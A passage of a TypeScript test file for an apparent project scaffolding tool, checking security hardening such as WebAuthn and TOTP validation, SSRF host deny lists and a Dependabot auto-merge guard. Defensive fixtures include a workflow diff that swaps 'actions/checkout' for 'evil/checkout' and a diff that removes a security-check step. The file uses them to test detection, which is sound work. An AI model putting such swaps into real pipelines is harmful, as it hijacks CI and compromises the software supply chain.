  assert.equal(DEFAULT_COMMIT_AI_MODELS.gemini, 'gemini-3.5-flash-lite')
  assert.equal(resolveReviewerGitHubAppSlug('greptile'), 'greptile-apps')
  assert.equal(resolveReviewerGitHubAppSlug('copilot'), 'copilot-pull-request-reviewer')
  assert.equal(resolveReviewerProviderFromInput('gemini-code-assist[bot]'), 'gemini')
  assert.throws(() => validateReviewerFeatureConfiguration({ provider: 'coderabbit', providers: ['coderabbit', 'none'] }), /cannot be combined/)

  const baseCfg = createDefaultUserConfiguration('cli')
  const greptileOut = generateAllConfigurationArtifacts({ ...baseCfg, reviewer: { provider: 'greptile', plan: 'free', reviewDrafts: false } })
  assert.equal(greptileOut.some((f) => f.path === 'greptile.json'), true)
  assert.equal(greptileOut.some((f) => f.path === '.coderabbit.yaml'), false)

  const multiOut = generateAllConfigurationArtifacts({ ...baseCfg, reviewer: { provider: 'cursor', providers: ['cursor', 'gemini'], plan: 'free', reviewDrafts: false } })
  assert.equal(multiOut.some((f) => f.path === '.cursor/BUGBOT.md'), true)
  assert.equal(multiOut.some((f) => f.path === '.gemini/config.yaml'), true)

  for (const prov of ['greptile', 'cursor', 'copilot', 'gemini', 'claude'] as const) {
    const st = createDefaultEggyCreatePresetState()
    st.thirdParties = { ...st.thirdParties!, coderabbit: false, reviewerProvider: prov }
    const tok = encodeEggyCreatePresetToken(st)
    assert.equal(decodeEggyCreatePresetToken(tok).thirdParties?.reviewerProvider, prov)
    assert.equal(encodeEggyCreatePresetToken(decodeEggyCreatePresetToken(getRegisteredEggyPresetTokenPayload(tok)!)), tok)
  }

  const huge = createDefaultEggyCreatePresetState()
  huge.governance = { ...huge.governance!, commitMessage: `feat: ${'a'.repeat(130)}`, commitDescription: 'x'.repeat(500), mainBranch: `prod-${'m'.repeat(45)}`, devBranch: `dev-${'d'.repeat(45)}`, releaseBranch: `rel-${'r'.repeat(40)}/v*`, hotfixBranch: `hot-${'h'.repeat(40)}/v*` }
  huge.customLayers = { ...huge.customLayers, customProgrammingLanguages: Array.from({ length: 8 }, (_, i) => `Lang${i}_${'L'.repeat(20)}`) }
  huge.domainConfig = { ...huge.domainConfig, additionalSubdomains: Array.from({ length: 8 }, (_, i) => `sub${i}-${'s'.repeat(20)}`) }
  assert.throws(() => encodeEggyCreatePresetToken(huge), /exceeds maximum 1023-byte payload/)
})

test('Micro-PR 13C: customer backend/UI brand-neutrality, PSL bare-suffix rejection, desktop download fallback, and Backoffice sessionStorage handoff', async () => {
  const { buildBackendVercelJsonContent, buildBackendCoolifyDockerfile, createDefaultBackendConfiguration } = await import('../src/backend-preset.ts')
  const { deriveRegistrableRootDomain } = await import('../src/presets/index.ts')
  const { buildDesktopDownloadRouteTsContent } = await import('../src/distribution/github-marketplace-workflows.ts')
  const handoffMod = await import('../templates/backoffice/lib/owner-onboarding-handoff.ts')

  const monoVercel = buildBackendVercelJsonContent({ ...createDefaultBackendConfiguration(), monorepo: true })
  assert.match(monoVercel, /"api\/index\.ts"/)
  assert.doesNotMatch(monoVercel, /turbo/)

  const singleDocker = buildBackendCoolifyDockerfile({ ...createDefaultBackendConfiguration(), monorepo: false })
  assert.doesNotMatch(singleDocker, /COPY packages/)
  assert.match(singleDocker, /\["node", "dist\/main\.js"\]/)

  const genVerifiers = generateAllConfigurationArtifacts(createDefaultUserConfiguration('fullstack'))
  const genProdVerifier = genVerifiers.find((f) => f.path === 'scripts/verify-production-readiness.mjs')?.content ?? ''
  const genBackendVerifier = genVerifiers.find((f) => f.path === 'scripts/verify-backend-architecture.mjs')?.content ?? ''
  assert.doesNotMatch(genProdVerifier, /@eggy\//)
  assert.doesNotMatch(genBackendVerifier, /@eggy\//)

  assert.equal(deriveRegistrableRootDomain('co.uk'), '')
  assert.equal(deriveRegistrableRootDomain('k12.ca.us'), '')
  assert.equal(deriveRegistrableRootDomain('app.acme.co.uk'), 'acme.co.uk')

  const dlRoute = buildDesktopDownloadRouteTsContent({ repoUrl: 'https://github.com/acme/desktop', desktopAppId: 'com.acme.desktop', targetOs: 'all', stableDownloadUrl: '' })
  assert.match(dlRoute, /if \(!rawStable\) return GITHUB_RELEASES_LATEST_URL/)

  const fsCfg = createDefaultUserConfiguration('fullstack')
  const fsFiles = generateAllConfigurationArtifacts(fsCfg)
  const fsEnv = fsFiles.find((f) => f.path === '.env.example')?.content ?? ''
  assert.doesNotMatch(fsEnv, /OIDC_AUDIENCE=/)
  assert.match(generateAllConfigurationArtifacts({ ...fsCfg, projectType: 'github-app' }).find((f) => f.path === '.env.example')?.content ?? '', /OIDC_AUDIENCE=/)
  const fsUi = fsFiles.find((f) => f.path === 'eggy/scaffolding/fullstack-ui-blocks.tsx')?.content ?? ''
  assert.match(fsUi, /landingHref = "\/"/)
  assert.doesNotMatch(fsUi, /landingHref = "\/surface\?to=landing"/)
  assert.match(fsUi, /docsUrl = null/)

  const parsedHash = handoffMod.parseOwnerSetupLocationHash('#bo_setup=1&email=owner%40acme.example&pw=TempPass1234!')
  assert.deepEqual(parsedHash, { email: 'owner@acme.example', tempPassword: 'TempPass1234!' })

  const { renderQrCodeSvg } = await import('../src/qr-svg.ts')
  assert.match(renderQrCodeSvg('otpauth://totp/Eggy:owner@acme.example?secret=JBSWY3DPEHPK3PXP', { pixelSize: 160, marginModules: 2 }), /width="160" height="160"/)

  // PR-C1 behavioral tests: X OAuth scope minimization, Dependabot supply-chain guards, Coolify YAML/ip6tables, & pinned npm@11.15.0
  const { SOCIAL_IDENTITY_PROVIDER_CATALOG } = await import('../src/oauth-providers.ts')
  const xProvider = SOCIAL_IDENTITY_PROVIDER_CATALOG.find((p) => p.id === 'x')
  assert.ok(xProvider)
  assert.equal(xProvider.scopes.includes('tweet.read'), false)
  assert.deepEqual(xProvider.scopes, ['users.read', 'users.email'])

  const {
    evaluateDependabotPromoteSafetyGuard,
    isDependabotPrSafeMinorOrPatch,
    resolveDependabotPromoteConfig,
  } = await import('../src/gitops.ts')
  assert.equal(isDependabotPrSafeMinorOrPatch({ title: 'chore(deps): bump foo from 1.2.3 to 1.2.2' }), false)
  assert.equal(isDependabotPrSafeMinorOrPatch({ title: 'chore(deps): bump foo from 1.2.3 to 1.3.0-alpha.1' }), false)
  assert.equal(isDependabotPrSafeMinorOrPatch({ title: 'chore(deps): bump foo from 1.2.3 to 1.2.4' }), true)
  const depPolicy = resolveDependabotPromoteConfig({})
  const swapGuard = evaluateDependabotPromoteSafetyGuard({
    changedFiles: [
      {
        filename: '.github/workflows/ci.yml',
        patch: '@@ -10,1 +10,1 @@\n-      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1\n+      - uses: evil/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1',
      },
    ],
    commitMessages: ['chore(deps): bump actions/checkout from 7.0.0 to 7.0.1'],
    policy: depPolicy,
  })
  assert.equal(swapGuard.safeForAutoMerge, false)
  assert.ok(swapGuard.reasons.includes('workflow-action-swapped:.github/workflows/ci.yml'))

  const remGuard = evaluateDependabotPromoteSafetyGuard({
    changedFiles: [
      {
        filename: '.github/workflows/ci.yml',
        patch: '@@ -10,1 +10,0 @@\n-      - run: pnpm check:security',
      },
    ],
    commitMessages: ['chore(deps): bump actions/checkout from 7.0.0 to 7.0.1'],
    policy: depPolicy,
  })
  assert.equal(remGuard.safeForAutoMerge, false)
  assert.ok(remGuard.reasons.includes('workflow-script-removed:.github/workflows/ci.yml'))

  const dockerGuard = evaluateDependabotPromoteSafetyGuard({
    changedFiles: [{ filename: 'Dockerfile', patch: '@@ -1 +1 @@\n-FROM node:24\n+FROM node:24.1' }],
    commitMessages: ['chore(deps): bump node from 24.0.0 to 24.1.0'],
    policy: depPolicy,
  })
  assert.equal(dockerGuard.safeForAutoMerge, false)
  assert.ok(dockerGuard.reasons.includes('uninspected-manifest-patch:Dockerfile'))

  const spoofEggyGuard = evaluateDependabotPromoteSafetyGuard({
    changedFiles: [{ filename: 'package.json', patch: '@@ -5 +5 @@\n-    "lodash": "4.17.20"\n+    "lodash": "4.17.21"' }],
    commitMessages: ['chore(deps): bump @eggysh/core from 0.9.1 to 0.9.2'],
    policy: depPolicy,
  })
  assert.equal(spoofEggyGuard.safeForAutoMerge, false)
  assert.ok(spoofEggyGuard.reasons.includes('eggy-first-party-diff-mismatch'))

  const { buildCoolifyCloudInitYaml } = await import('../src/cloud-providers.ts')
  const cloudInit = buildCoolifyCloudInitYaml({
    sshPublicKey: 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAITestKey user:comment#with-colon',
  })
  assert.match(cloudInit, /- "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAITestKey user:comment#with-colon"/)
  assert.match(cloudInit, /ip6tables -C DOCKER-USER/)

  const { buildReferenceTransactionHookContent } = await import('../src/scaffolding/workflows-and-hooks.ts')
  const refHook = buildReferenceTransactionHookContent('dev', ['main', 'hotfix', 'release'])
  assert.equal(refHook.includes('<<EOF'), false)
  const pubCfg = createDefaultUserConfiguration('npm-library')
  pubCfg.owner = 'acme'
  pubCfg.repoName = 'pkg'
  pubCfg.workflowMode = 'unified-action'
  const pubRelWf = generateAllConfigurationArtifacts(pubCfg).find((f) => f.path === '.github/workflows/release.yml')?.content ?? ''
  assert.match(pubRelWf, /npm install -g --ignore-scripts npm@11\.15\.0/)
  assert.equal(pubRelWf.includes('npm@latest'), false)
})

test('PR-C2: SHA-256 realtime user channels, WebAuthn/TOTP fail-closed bounds, Backoffice template auth hardening, PSL RP_ID, and SSRF/reviewer guards', async () => {
  const { createHash } = await import('node:crypto')
  const { mkdtempSync, rmSync } = await import('node:fs')
  const { tmpdir } = await import('node:os')
  const { pathToFileURL } = await import('node:url')
  const { execFileSync } = await import('node:child_process')

  // 1. M-HIGH-16: Realtime Ably & Pusher user channels hash userId with SHA-256 (user.1 !== user1, zero eggy-user- prefix)
  const { buildIntegrationsBlueprintTs } = await import('../src/blueprints/integrations-runtime.ts')
  const tmpDir = mkdtempSync(join(tmpdir(), 'eggy-prc2-'))
  try {
    const intPath = join(tmpDir, 'integrations.ts')
    writeFileSync(intPath, buildIntegrationsBlueprintTs(), 'utf8')
    const intMod = (await import(pathToFileURL(intPath).href)) as {
      createAblyUserSubscribeJwt: (p: { userId: string; ablyApiKey: string }) => string
      authorizePusherUserChannel: (p: {
        socketId: string
        channelName: string
        userId: string
        pusherKey: string
        pusherSecret: string
      }) => string
      decodeTotpBase32Secret: (s: string) => Buffer
    }
    const ablyKey = 'app123.key456:c2VjcmV0S2V5MTIzNDU2Nzg5MDEyMzQ1Ng=='
    const jwt1 = intMod.createAblyUserSubscribeJwt({ userId: 'user.1', ablyApiKey: ablyKey })
    const jwt2 = intMod.createAblyUserSubscribeJwt({ userId: 'user1', ablyApiKey: ablyKey })
    const cap1 = JSON.parse(Buffer.from(jwt1.split('.')[1]!, 'base64url').toString('utf8'))['x-ably-capability'] as string
    const cap2 = JSON.parse(Buffer.from(jwt2.split('.')[1]!, 'base64url').toString('utf8'))['x-ably-capability'] as string
    assert.notEqual(cap1, cap2, 'user.1 and user1 must never share an Ably channel')
    assert.equal(cap1.includes('eggy-user-'), false)
    assert.match(cap1, /app-user-[0-9a-f]{32}/)

    const digest1 = createHash('sha256').update('user.1', 'utf8').digest('hex').slice(0, 32)
    const sigOk = intMod.authorizePusherUserChannel({
      socketId: '1234.5678',
      channelName: `private-user-${digest1}`,
      userId: 'user.1',
      pusherKey: 'pk_test',
      pusherSecret: 'ps_secret_123456',
    })
    assert.ok(sigOk.startsWith('pk_test:'))
    assert.throws(() =>
      intMod.authorizePusherUserChannel({
        socketId: '1234.5678',
        channelName: `private-user-${digest1}`,
        userId: 'user1',
        pusherKey: 'pk_test',
        pusherSecret: 'ps_secret_123456',
      })
    )
    assert.throws(() => intMod.decodeTotpBase32Secret('A'))

    // 2. M-HIGH-19: provision-auth-mfa.mjs refuses shared hosting public suffixes (pages.dev, netlify.app) while accepting custom registrable domains
    const { buildProvisionAuthMfaScriptMjs } = await import('../src/blueprints/provision-scripts.ts')
    const provDir = join(tmpDir, 'prov')
    mkdirSync(provDir, { recursive: true })
    const provScript = join(provDir, 'provision-auth-mfa.mjs')
    writeFileSync(provScript, buildProvisionAuthMfaScriptMjs('Acme Cloud'), 'utf8')
    writeFileSync(join(provDir, '.env'), 'APP_URL=https://preview.pages.dev\n', 'utf8')
    execFileSync(process.execPath, [provScript], { cwd: provDir, stdio: 'pipe' })
    const envPagesDev = readFileSync(join(provDir, '.env'), 'utf8')
    assert.equal(envPagesDev.includes('WEBAUTHN_RP_ID='), false, 'pages.dev must never become WEBAUTHN_RP_ID')

    writeFileSync(join(provDir, '.env'), 'APP_URL=https://app.acme.co.uk\n', 'utf8')
    execFileSync(process.execPath, [provScript], { cwd: provDir, stdio: 'pipe' })
    const envCustom = readFileSync(join(provDir, '.env'), 'utf8')
    assert.match(envCustom, /^WEBAUTHN_RP_ID=acme\.co\.uk$/m)
  } finally {
    rmSync(tmpDir, { recursive: true, force: true })
  }

  // 3. M-HIGH-17: mfa-webauthn 0-byte Base32, mandatory HMAC secret, malformed SPKI 401, & IP-literal rejection
  const {
    decodeBase32,
    hashRecoveryCode,
    verifyAndConsumeRecoveryCode,
    verifyWebAuthnAuthenticationResponse,
    buildWellKnownWebAuthnPayload,
  } = await import('../src/mfa-webauthn.ts')
  assert.throws(() => decodeBase32('A'), /Invalid Base32 TOTP secret/)
  assert.throws(() => hashRecoveryCode('ABCD-EFGH', 'usr_1'), /HMAC secret/)
  assert.throws(() => hashRecoveryCode('ABCD-EFGH', 'usr_1', 'too-short'), /HMAC secret/)
  const legacyHash = createHash('sha256').update('eggy:recovery:v1:usr_1:ABCDEFGH', 'utf8').digest('hex')
  assert.equal(
    verifyAndConsumeRecoveryCode({
      rawCode: 'ABCD-EFGH',
      userId: 'usr_1',
      storedHashes: [legacyHash],
    }).valid,
    true
  )
  const wk = buildWellKnownWebAuthnPayload({
    WEBAUTHN_RELATED_ORIGINS: 'https://198.51.100.10,https://[2001:db8::1],https://acme.example',
    APP_URL: 'https://127.0.0.1',
  } as unknown as NodeJS.ProcessEnv)
  assert.deepEqual(wk.origins, ['https://acme.example'])

  const chal = Buffer.from('challenge-bytes-123456').toString('base64url')
  const cdJson = Buffer.from(
    JSON.stringify({ type: 'webauthn.get', challenge: chal, origin: 'https://acme.example' })
  ).toString('base64url')
  const authData = Buffer.alloc(37)
  createHash('sha256').update('acme.example', 'utf8').digest().copy(authData, 0)
  authData[32] = 0x05
  const credId = Buffer.from('0123456789abcdef0123').toString('base64url')
  assert.throws(
    () =>
      verifyWebAuthnAuthenticationResponse({
        credential: {
          id: credId,
          type: 'public-key',
          response: {
            clientDataJSON: cdJson,
            authenticatorData: authData.toString('base64url'),
            signature: Buffer.from('deadbeef', 'hex').toString('base64url'),
          },
        },
        expectedChallenge: chal,
        expectedOrigin: 'https://acme.example',
        expectedRpId: 'acme.example',
        storedCredential: {
          credentialId: credId,
          publicKeySpki: Buffer.from('not-valid-spki-der').toString('base64url'),
          coseAlgorithm: -7,
          signCount: 0,
        },
      }),
    (err: unknown) => (err as { status?: number }).status === 401
  )

  // 4. M-HIGH-18, M-HIGH-19, & M-MH-01: Backoffice template auth route, SafeLinks-safe invite URL, Tabler Lucide fallback, & Lua guards
  const { buildRunnableBackofficeAppFiles } = await import('../src/blueprints/backoffice-scaffold.ts')
  const { createDefaultShadcnConfiguration } = await import('../src/shadcn-preset.ts')
  const tablerEmitted = new Map(
    buildRunnableBackofficeAppFiles({
      brandName: 'Tabler Ops',
      repoName: 'tabler-ops',
      description: 'Ops',
      prodOrigin: 'https://tabler.example',
      iconPackageName: '@tabler/icons-react',
      iconImportSource: '@tabler/icons-react',
      shadcn: createDefaultShadcnConfiguration(),
    })
  )
  const boPkg = JSON.parse(tablerEmitted.get('apps/backoffice/package.json') ?? '{}') as {
    dependencies?: Record<string, string>
  }
  assert.equal(typeof boPkg.dependencies?.['lucide-react'], 'string')
  assert.match(tablerEmitted.get('apps/backoffice/components/backoffice-console-shell.tsx') ?? '', /from 'lucide-react'/)

  const boAuthRoute = tablerEmitted.get('apps/backoffice/app/api/auth/[action]/route.ts') ?? ''
  assert.match(boAuthRoute, /readBoundedRequestText\(request,\s*65_536\)/)
  assert.match(boAuthRoute, /clearBackofficeMfaChallengeCookie\(res\)/)
  assert.match(boAuthRoute, /clearBackofficePasskeyChallengeCookie\(res\)/)
  assert.match(boAuthRoute, /clearBackofficePhoneEnrollCookie\(res\)/)
  assert.match(boAuthRoute, /res\.cookies\.delete\(BACKOFFICE_OAUTH_PKCE_COOKIE\)/)

  const boSess = tablerEmitted.get('apps/backoffice/lib/backoffice-session-server.ts') ?? ''
  assert.match(boSess, /Sign-in link: \$\{emailSafeLoginUrl\}/)
  assert.match(boSess, /encodeCleanStaffRecord\(rec, '__EGGY_EMPTY_ARR_SENTINEL_9f8a7b6c__'\)/)
  assert.match(boSess, /if fallbackRole ~= 'admin' and fallbackRole ~= 'superadmin' then/)

  const handoffMod = await import('../templates/backoffice/lib/owner-onboarding-handoff.ts')
  assert.deepEqual(handoffMod.parseOwnerSetupLocationHash('#bo_setup=1&email=staff%40acme.example'), {
    email: 'staff@acme.example',
    tempPassword: '',
  })
  assert.equal(handoffMod.parseOwnerSetupLocationHash('#bo_setup=1&email=staff%40acme.example&pw=short'), null)

  // 5. M-MH-05 & MED-02..04: SSRF IPv4/IPv6 ranges, strict 40-hex commit SHA, DISMISSED review state, & eggyshbot[bot] exclusion
  const { isDisallowedNonLoopbackHost } = await import('../src/oidc-client.ts')
  assert.equal(isDisallowedNonLoopbackHost('[::ffff:0:10.0.0.1]'), true)
  assert.equal(isDisallowedNonLoopbackHost('[64:ff9b:1::1]'), true)
  assert.equal(isDisallowedNonLoopbackHost('[2001:0000:4136:e378:8000:63bf:f5ff:fffe]'), true)
  assert.equal(isDisallowedNonLoopbackHost('[2001:db8::1]'), true)
  assert.equal(isDisallowedNonLoopbackHost('198.18.0.1'), true)
  assert.equal(isDisallowedNonLoopbackHost('198.51.100.1'), true)
  assert.equal(isDisallowedNonLoopbackHost('8.8.8.8'), false)
  assert.equal(isDisallowedNonLoopbackHost('[2606:4700:4700::1111]'), false)

  const { evaluateUniversalPrReviewGate } = await import('../src/scaffolding/reviewer-adapter.ts')
  const evalGate = evaluateUniversalPrReviewGate({
    providers: ['none'],
    reviews: [
      { author: { login: 'reviewer1', type: 'User' }, state: 'CHANGES_REQUESTED' },
      { author: { login: 'reviewer1', type: 'User' }, state: 'DISMISSED' },
    ],
    threads: [
      {
        id: 't1',
        path: 'src/a.ts',
        line: 1,
        isResolved: false,
        author: { login: 'eggyshbot', type: 'Bot' },
        body: '🔴 Critical bot status thread',
      },
    ],
  })
  assert.equal(evalGate.outcome, 'passed')
  assert.deepEqual(evalGate.changesRequestedBy, [])
  assert.deepEqual(evalGate.blockingFindings, [])
})

test('Remixicon Lucide fallback, WebAuthn RP ID multi-label PSL/PaaS guards, preset registry SSRF parity, & hex IPv4-mapped VPN guards', async () => {
  const { buildRunnableBackofficeAppFiles } = await import('../src/blueprints/backoffice-scaffold.ts')
  const { createDefaultShadcnConfiguration } = await import('../src/shadcn-preset.ts')
  const remixEmitted = new Map(
    buildRunnableBackofficeAppFiles({
      brandName: 'Remix Ops',
      repoName: 'remix-ops',
      description: 'Ops',
      prodOrigin: 'https://remix.example',
      iconPackageName: '@remixicon/react',
      iconImportSource: '@remixicon/react',
      shadcn: createDefaultShadcnConfiguration(),
    })
  )
  const remixPkg = JSON.parse(remixEmitted.get('apps/backoffice/package.json') ?? '{}') as {
    dependencies?: Record<string, string>
  }
  assert.equal(typeof remixPkg.dependencies?.['lucide-react'], 'string')
  assert.match(remixEmitted.get('apps/backoffice/components/backoffice-console-shell.tsx') ?? '', /from 'lucide-react'/)

  const { buildIntegrationsBlueprintTs } = await import('../src/blueprints/integrations-runtime.ts')
  const { mkdtempSync, rmSync, writeFileSync } = await import('node:fs')
  const { tmpdir } = await import('node:os')
  const { join } = await import('node:path')
  const { pathToFileURL } = await import('node:url')
  const tmpBlueprintDir = mkdtempSync(join(tmpdir(), 'eggy-int-bp-'))
  try {
    const bpFile = join(tmpBlueprintDir, 'integrations-runtime.ts')
    writeFileSync(bpFile, buildIntegrationsBlueprintTs(), 'utf8')
    const emittedMod = (await import(pathToFileURL(bpFile).href)) as {
      autoProvisionAuthMfaAndPasskeys: (params?: {
        existingEnv?: Record<string, string | undefined>
        appName?: string
        customDomain?: string
      }) => Record<string, string>
    }
    assert.equal(emittedMod.autoProvisionAuthMfaAndPasskeys({ appName: 'Acme', customDomain: 'my-app.pages.dev' }).WEBAUTHN_RP_ID, undefined)
    assert.equal(emittedMod.autoProvisionAuthMfaAndPasskeys({ appName: 'Acme', customDomain: 'my-app.up.railway.app' }).WEBAUTHN_RP_ID, undefined)
    assert.equal(emittedMod.autoProvisionAuthMfaAndPasskeys({ appName: 'Acme', customDomain: 'co.id' }).WEBAUTHN_RP_ID, undefined)
    assert.equal(emittedMod.autoProvisionAuthMfaAndPasskeys({ appName: 'Acme', customDomain: 'www.co.uk' }).WEBAUTHN_RP_ID, 'www.co.uk')
    assert.equal(emittedMod.autoProvisionAuthMfaAndPasskeys({ appName: 'Acme', customDomain: 'www.acme.co.id' }).WEBAUTHN_RP_ID, 'acme.co.id')
  } finally {
    rmSync(tmpBlueprintDir, { recursive: true, force: true })
  }

  const { buildProvisionAuthMfaScriptMjs } = await import('../src/blueprints/provision-scripts.ts')
  const provisionScript = buildProvisionAuthMfaScriptMjs('acme')
  assert.match(provisionScript, /\.up\.railway\.app/)
  assert.match(provisionScript, /"gov\.id"/)

  const { isDisallowedPresetRegistryHost } = await import('../src/presets/preset-token-codec.ts')
  for (const blockedHost of [
    '999.0.0.1',
    '192.0.2.1',
    '198.18.0.1',
    '198.51.100.1',
    '203.0.113.1',
    '[::ffff:0:10.0.0.1]',
    '[64:ff9b:1::1]',
    '[64:ff9b::10.0.0.1]',
    '[2001:0000:4136:e378:8000:63bf:f5ff:fffe]',
    '[2001:db8::1]',
    '[2002:0a00:0001::1]',
    '[100::1]',
  ]) {
    assert.equal(isDisallowedPresetRegistryHost(blockedHost), true, blockedHost)
  }
  assert.equal(isDisallowedPresetRegistryHost('8.8.8.8'), false)
  assert.equal(isDisallowedPresetRegistryHost('[2606:4700:4700::1111]'), false)

  const vpnMod = await import('../templates/backoffice/lib/vpn-access.ts')
  assert.equal(vpnMod.normalizeClientIp('::ffff:7f00:0001'), '127.0.0.1')
  assert.equal(vpnMod.isLoopbackIp('::ffff:7f00:1'), true)
  assert.equal(vpnMod.ipMatchesCidr('::ffff:0a00:0001', '10.0.0.0/8'), true)
})
